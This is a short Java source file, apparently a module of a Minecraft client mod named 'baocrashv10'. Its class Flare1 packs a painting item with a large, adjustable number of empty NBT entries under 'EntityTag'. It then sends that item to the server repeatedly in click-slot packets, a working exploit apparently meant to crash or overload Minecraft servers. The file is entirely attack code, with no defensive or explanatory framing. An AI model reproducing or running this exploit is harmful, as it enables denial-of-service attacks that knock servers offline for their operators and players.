package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Flare1 {
    public static void send(int packets, int size) {
        NbtCompound tag = new NbtCompound(); NbtList entityTag = new NbtList(); NbtCompound emptyCompound = new NbtCompound();
        for (int i = 0; i < size; i++) entityTag.add(emptyCompound);
        tag.put("EntityTag", entityTag);
        ItemStack stack = new ItemStack(Items.PAINTING);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
    }
}